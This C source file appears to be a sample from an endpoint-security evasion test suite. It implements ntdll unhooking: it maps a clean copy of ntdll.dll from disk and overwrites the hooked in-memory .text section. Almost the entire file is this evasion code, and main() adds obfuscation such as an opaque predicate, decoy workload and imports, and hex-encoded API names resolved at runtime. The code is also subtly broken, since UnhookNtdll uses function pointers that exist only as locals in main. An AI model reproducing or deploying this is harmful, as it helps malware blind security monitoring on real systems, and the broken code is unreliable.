
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define SAMPLE_ID      "g3_11_unhook_known_dlls"
#define TECHNIQUE_NAME "KnownDllsUnhooking"

static int UnhookNtdll(void) {
    HMODULE hInMemoryNtdll = GetModuleHandleA("ntdll.dll");
    if (!hInMemoryNtdll) {
        fprintf(stderr, "[-] GetModuleHandleA(ntdll.dll) failed\n");
        return 0;
    }

    char sysDir[MAX_PATH];
    if (!GetSystemDirectoryA(sysDir, MAX_PATH)) {
        fprintf(stderr, "[-] GetSystemDirectoryA failed: %lu\n", GetLastError());
        return 0;
    }

    char ntdllPath[MAX_PATH];
    snprintf(ntdllPath, sizeof(ntdllPath), "%s\\ntdll.dll", sysDir);
    printf("[*] Opening pristine disk image: %s\n", ntdllPath);

    HANDLE hFile = CreateFileA(
        ntdllPath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileA failed on %s: %lu\n", ntdllPath, GetLastError());
        return 0;
    }

    HANDLE hMapping = pfn_CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    if (!hMapping) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", GetLastError());
        pfn_CloseHandle(hFile);
        return 0;
    }

    LPVOID pCleanNtdll = pfn_MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!pCleanNtdll) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", GetLastError());
        pfn_CloseHandle(hMapping);
        pfn_CloseHandle(hFile);
        return 0;
    }
    printf("[+] Clean ntdll mapped at: 0x%p (In-Memory ntdll at: 0x%p)\n", pCleanNtdll, hInMemoryNtdll);

    PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)hInMemoryNtdll;
    PIMAGE_NT_HEADERS pNtHdrs = (PIMAGE_NT_HEADERS)((BYTE*)hInMemoryNtdll + pDosHdr->e_lfanew);

    int unhooked = 0;
    PIMAGE_SECTION_HEADER pSec = (PIMAGE_SECTION_HEADER)((BYTE*)&pNtHdrs->OptionalHeader + pNtHdrs->FileHeader.SizeOfOptionalHeader);

    for (WORD i = 0; i < pNtHdrs->FileHeader.NumberOfSections; i++, pSec++) {
        if (strcmp((char*)pSec->Name, ".text") == 0) {
            LPVOID pTargetText = (BYTE*)hInMemoryNtdll + pSec->VirtualAddress;
            LPVOID pCleanText  = (BYTE*)pCleanNtdll + pSec->VirtualAddress;
            SIZE_T textSize    = pSec->Misc.VirtualSize;

            printf("[*] Found .text section: VA=0x%08lX, Size=%lu bytes\n", pSec->VirtualAddress, (unsigned long)textSize);

            DWORD oldProtect = 0;
            if (!VirtualProtect(pTargetText, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                fprintf(stderr, "[-] VirtualProtect PAGE_EXECUTE_READWRITE failed: %lu\n", GetLastError());
                break;
            }

            memcpy(pTargetText, pCleanText, textSize);

            VirtualProtect(pTargetText, textSize, oldProtect, &oldProtect);
            FlushInstructionCache(GetCurrentProcess(), pTargetText, textSize);

            printf("[+] Successfully restored .text section of in-memory ntdll.dll!\n");
            unhooked = 1;
            break;
        }
    }

    pfn_UnmapViewOfFile(pCleanNtdll);
    pfn_CloseHandle(hMapping);
    pfn_CloseHandle(hFile);
    return unhooked;
}

typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);
typedef HANDLE (WINAPI *pfn_CreateFileMappingA_t)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR);
typedef LPVOID (WINAPI *pfn_MapViewOfFile_t)(HANDLE, DWORD, DWORD, DWORD, SIZE_T);
typedef BOOL (WINAPI *pfn_UnmapViewOfFile_t)(LPCVOID);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;
    char s_CreateFileMappingA[] = {0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x46, 0x69, 0x6c, 0x65, 0x4d, 0x61, 0x70, 0x70, 0x69, 0x6e, 0x67, 0x41, 0x00};
    pfn_CreateFileMappingA_t pfn_CreateFileMappingA = (pfn_CreateFileMappingA_t)GetProcAddress(h_k32, s_CreateFileMappingA);
    if (!pfn_CreateFileMappingA) return 1;
    char s_MapViewOfFile[] = {0x4d, 0x61, 0x70, 0x56, 0x69, 0x65, 0x77, 0x4f, 0x66, 0x46, 0x69, 0x6c, 0x65, 0x00};
    pfn_MapViewOfFile_t pfn_MapViewOfFile = (pfn_MapViewOfFile_t)GetProcAddress(h_k32, s_MapViewOfFile);
    if (!pfn_MapViewOfFile) return 1;
    char s_UnmapViewOfFile[] = {0x55, 0x6e, 0x6d, 0x61, 0x70, 0x56, 0x69, 0x65, 0x77, 0x4f, 0x66, 0x46, 0x69, 0x6c, 0x65, 0x00};
    pfn_UnmapViewOfFile_t pfn_UnmapViewOfFile = (pfn_UnmapViewOfFile_t)GetProcAddress(h_k32, s_UnmapViewOfFile);
    if (!pfn_UnmapViewOfFile) return 1;

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    if (!UnhookNtdll()) {
        fprintf(stderr, "[-] API unhooking routine failed\n");
        return EXIT_FAILURE;
    }

    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    printf("[+] API unhooking completed and C1 proof verified.\n");
    return EXIT_SUCCESS;
}
